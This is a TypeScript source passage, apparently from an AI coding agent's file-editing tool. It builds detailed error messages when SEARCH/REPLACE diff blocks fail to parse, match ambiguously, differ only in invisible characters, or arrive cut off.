  const flat = (v: string): string => v.replace(/[\s\u00a0\u200b\ufeff]+/g, ' ').trim();
  return flat(a) === flat(b);
}

/**
 * The characters a reader cannot see, made into ones they can.
 *
 * Only applied when the two sides would otherwise print the same, so an
 * ordinary report is unchanged: indentation is not noise until it is the
 * difference.
 */
export function revealInvisibles(line: string): string {
  const GLYPH: Record<string, string> = {
    '\t': '\u2192',
    '\r': '\u240d',
    '\u00a0': '\u2422',
    '\u200b': '\u2400',
    '\ufeff': '\u2400',
  };
  // A space in the middle of a line reads fine; it is the ends where it
  // vanishes, so those are the runs that get marked.
  const m = /^( *)([\s\S]*?)( *)$/.exec(line);
  const lead = m?.[1] ?? '';
  const body = m?.[2] ?? line;
  const trail = m?.[3] ?? '';
  const dots = (v: string): string => v.replace(/ /g, '\u00b7');
  const inner = body.replace(/[\t\r\u00a0\u200b\ufeff]/g, (c) => GLYPH[c] ?? '\u00b7');
  return dots(lead) + inner + dots(trail);
}

export function describeMatchFailures(failures: ReadonlyArray<MatchFailure>, total: number): string {
  const out: string[] = [
    `Failed to match ${failures.length}/${total} block(s) — ${missKind(failures)}.`,
  ];
  for (const f of failures) {
    const head = f.search.split('\n').find((l) => l.trim()) ?? '';
    const label = `SEARCH starting "${head.trim().slice(0, 60)}${head.trim().length > 60 ? '…' : ''}"`;
    out.push('');
    if (f.ambiguous && f.ambiguous.length > 0) {
      // Nothing was edited: the old matcher took the first occurrence and
      // said nothing, which rewrote the wrong function.
      out.push(`${label} matches ${f.ambiguous.length} places (lines ${f.ambiguous.join(', ')}), so nothing was edited.`);
      const shown = (v: Neighbour | null): string =>
        v === null ? '(start/end of file)' : v.text.trim() ? v.text.trimEnd() : '(blank)';
      const matches = f.ambiguous;
      const around = (f.neighbours ?? []).slice(0, matches.length);
      const span = f.search.replace(/\n+$/, '').split('\n').length;
      /** How many lines out this side's copies first differ, or null when
       *  they never do within the reach `neighboursOf` walked. */
      const apart = (side: 'above' | 'below'): number | null => {
        const texts = around.map((n) => n[side]?.text ?? null);
        if (texts.every((t) => t === texts[0])) return null;
        const i = around.findIndex((n) => n[side] !== null);
        if (i === -1) return null;
        const n = around[i]![side]!;
        return side === 'above' ? matches[i]! - n.line : n.line - (matches[i]! + span - 1);
      };
      const up = apart('above');
      const down = apart('below');
      // Above wins whenever it can tell the copies apart, even when below is
      // nearer: what names a block — its function, its key — sits above it,
      // and the line that differs below is usually the NEXT block's name,
      // which the SEARCH would then have to carry through REPLACE unchanged.
      const side = up !== null ? 'above' : down !== null ? 'below' : null;
      const distance = side === 'above' ? up! : side === 'below' ? down! : 1;
      if (side !== null && distance > 1 && up !== 1 && down !== 1) {
        // The copies agree past the lines next to them; name the one where
        // they stop agreeing, with its line number, so it can be copied.
        out.push(
          `The ${distance - 1} line(s) ${side} every copy are identical too; the first line that tells them apart is ${distance} lines ${side === 'above' ? 'up' : 'down'}:`
        );
        for (let i = 0; i < around.length; i++) {
          const n = around[i]![side];
          out.push(`  line ${f.ambiguous[i]} │ ${n ? `line ${n.line}: ${shown(n)}` : shown(null)}`);
        }
        out.push(
          // "One block" is said outright: told to "include every line", a
          // model sent each line as its own edit, and each was ambiguous.
          side === 'above'
            ? 'Send ONE SEARCH block that starts at that line and runs down through what you are changing — not one block per line — with the same span in REPLACE, so it matches exactly one place.'
            : 'Send ONE SEARCH block that runs from what you are changing down through that line — not one block per line — with the same span in REPLACE, so it matches exactly one place.'
        );
        continue;
      }
      for (let i = 0; i < around.length; i++) {
        const n = around[i]!;
        out.push(`  line ${f.ambiguous[i]} │ above: ${shown(n.above)}`);
        out.push(`  ${' '.repeat(String(f.ambiguous[i]).length + 5)}│ below: ${shown(n.below)}`);
      }
      out.push(
        side !== null
          ? 'Add the neighbouring line that differs between them to your SEARCH (and to REPLACE, if it should stay), so it matches exactly one place.'
          : 'Include enough surrounding lines that the SEARCH matches exactly one place.'
      );
      continue;
    }
    out.push(`${label} is not in the file.`);
    // The block started where it should and drifted. Naming the one line that
    // drifted is the edit; the region is a page to look for it in.
    const drift = firstDivergence(f.search, f.nearest);
    if (drift) {
      out.push(
        `It matches until line ${drift.searchLine} of your SEARCH, which is line ${drift.fileLine} of the file.`
      );
      const hidden = readsTheSame(drift.sent, drift.found);
      const show = (v: string): string => (hidden ? revealInvisibles(v) : v);
      out.push(`  you sent │ ${show(drift.sent)}`);
      out.push(`  the file │ ${show(drift.found)}`);
      if (hidden) {
        out.push(
          'They differ only in characters that do not print, shown above as ' +
            '· space, → tab, ␍ carriage return, ␢ non-breaking space.'
        );
      }
      out.push('Fix that line to what the file has, and send the block again.');
      continue;
    }
    if (f.nearest) {
      const width = String(f.nearest.startLine + f.nearest.lines.length - 1).length;
      out.push(`Closest region, lines ${f.nearest.startLine}-${f.nearest.startLine + f.nearest.lines.length - 1}:`);
      f.nearest.lines.forEach((line, i) => {
        out.push(`  ${String(f.nearest!.startLine + i).padStart(width)} | ${line}`);
      });
      out.push('Copy the SEARCH text from these lines exactly as they appear.');
    } else {
      out.push('Nothing in the file resembles it — read_file the file again before retrying.');
    }
  }
  return out.join('\n');
}

/**
 * Parse SEARCH/REPLACE blocks.
 *
 * The diff is normalised first: a model that emits \r\n (or pastes a block out
 * of a CRLF file) used to parse to ZERO blocks, because the markers are matched
 * against a literal \n. The tool then reported "check the marker syntax" for a
 * diff whose syntax was perfectly correct, and the model had no way to tell
 * what was wrong.
 *
 * The divider also accepts `<<<<<<< REPLACE`. Two of the three markers in this
 * format name themselves, so a model that has seen the opening `<<<<<<< SEARCH`
 * and the closing `>>>>>>> REPLACE` reasons its way to `<<<<<<< REPLACE` for the
 * middle one — measured, in a real run, three times in a row against the same
 * file, because the rejection never showed what the right divider was. The
 * position is unambiguous: whatever sits between a SEARCH opener and a REPLACE
 * closer IS the divider, so accepting the variant costs nothing a stricter
 * parser was buying.
 */

/** The canonical shape, quoted back whenever a diff fails to parse. */
const SR_FORMAT = [
  '<<<<<<< SEARCH',
  '... exact text from the file ...',
  '=======',
  '... text to replace it with ...',
  '>>>>>>> REPLACE',
].join('\n');

/**
 * Say what is actually wrong with a diff that parsed to nothing.
 *
 * "Check the marker syntax" names the category and withholds the answer, so a
 * model that guessed one marker wrong had no way to converge — it re-sent the
 * same broken divider on the next two turns. Naming the missing marker and
 * showing the format turns a dead end into one correction.
 */
/**
 * Replacement characters above which a missing closing marker reads as a cut
 * rather than as a forgotten line.
 *
 * 200, from the two archived cases: 706 and 872 characters, against the short
 * hand-written blocks that genuinely do drop their terminator. It is a
 * threshold on a judgement, so it is written where it can be argued with
 * rather than buried in the condition.
 */
const LONG_REPLACEMENT_CHARS = 200;

export function diagnoseSearchReplace(diff: string): string {
  const d = normalizeEol(diff);
  const hasOpen = /<{5,}[ \t]*SEARCH/.test(d);
  const hasDivider = /^(?:={5,}|<{5,}[ \t]*REPLACE)$/m.test(d);
  const hasClose = /^>{5,}[ \t]*REPLACE/m.test(d);

  // A block that stops AT its divider, with nothing after it. Same cut-off as
  // the case below and it used to fall through to "missing the closing
  // marker" — the same wrong lesson one marker later. Told to add a
  // terminator, a model that was cut off resends the same oversized edit.
  // (The seventh of the seven failures measured on 2026-09-13 was exactly
  // this: the diff ended on the `=======` line.)
  //
  // The question is about the END of the diff, not about whether SOME
  // divider has content after it. Written the second way it missed the very
  // case it was added for: pulled out of the archive byte for byte, that
  // diff had already written its replacement and stopped on a SECOND
  // `=======`, so the FIRST divider was followed by content, the answer was
  // no, and it fell through to "Missing the closing >>>>>>> REPLACE line" —
  // the wrong lesson one marker later. The fixture standing in for it here
  // had been simplified to a single trailing divider, which is the one shape
  // the old test could not fail on.
  const lastLine = d.replace(/\s+$/, '').split('\n').pop() ?? '';
  const endsAtDivider =
    hasOpen && hasDivider && !hasClose && /^(?:={5,}|<{5,}[ \t]*REPLACE)[ \t]*$/.test(lastLine);

  /**
   * A LONG replacement that is missing only its closing marker.
   *
   * The detector above was written for a cut that lands before or at the
   * divider, because that is what the 2026-09-13 fixtures were. Reading the
   * archive back a week later gave the other half, twice in one conversation
   * eight seconds apart: 706 and 872 characters of replacement, both stopping
   * mid-function, both told "Missing the closing >>>>>>> REPLACE line". That
   * is a lesson in syntax for a model whose syntax was right, and it resent
   * the same oversized edit.
   *
   * The threshold is what separates the two readings honestly. Below it, a
   * block missing only its terminator is a model that forgot a line — the
   * usual mistake, and one worth naming as itself. Above it, eighteen
   * characters missing from several hundred is a cut.
   */
  const afterDivider = hasDivider
    ? d.split(/^(?:={5,}|<{5,}[ 	]*REPLACE)[ 	]*$/m).slice(1).join('')
    : '';
  const cutAfterDivider =
    hasOpen && hasDivider && !hasClose && afterDivider.trim().length >= LONG_REPLACEMENT_CHARS;

  let why: string;
  // An opener, some search text, and then the diff simply stops. Naming the
  // divider here is the wrong answer to the right observation: nothing is
  // missing from a block the model wrote, the block never finished arriving
  // (measured 2026-09-13 — six of seven parse failures in one run had this
  // exact shape, and every one was told to fix a marker).
  if (cutAfterDivider) {
    why =
      'The block never finished: the replacement is here but the closing marker is not, ' +
      'which is what a cut-off argument looks like rather than a line you forgot. ' +
      'Send it again in smaller pieces — several short items in `edits` cannot lose a ' +
      'terminator the way one long `diff` can.';
  } else if ((hasOpen && !hasDivider && !hasClose) || endsAtDivider) {
    why =
      'The block never finished: the diff stops partway through, with no closing marker. ' +
      'That is what a cut-off argument looks like, not a marker you forgot. ' +
      'Send this edit again on its own, and make it smaller if it was long.';
  } else if (!hasOpen && !hasDivider && !hasClose) {
    why = 'The diff contains no SEARCH/REPLACE markers at all.';
  } else if (!hasOpen) {
    why = 'Missing the opening "<<<<<<< SEARCH" line.';
  } else if (!hasDivider) {
    why = 'Missing the "=======" divider between the search text and the replacement.';
  } else if (!hasClose) {
    why = 'Missing the closing ">>>>>>> REPLACE" line.';
  } else {
    why =
      'The markers are present but not in the order SEARCH → divider → REPLACE, ' +
      'or a marker is not alone on its line.';
  }
  return `No SEARCH/REPLACE blocks parsed. ${why}\n\nUse exactly this shape:\n${SR_FORMAT}`;
}

// suppress unused import warning
void path;
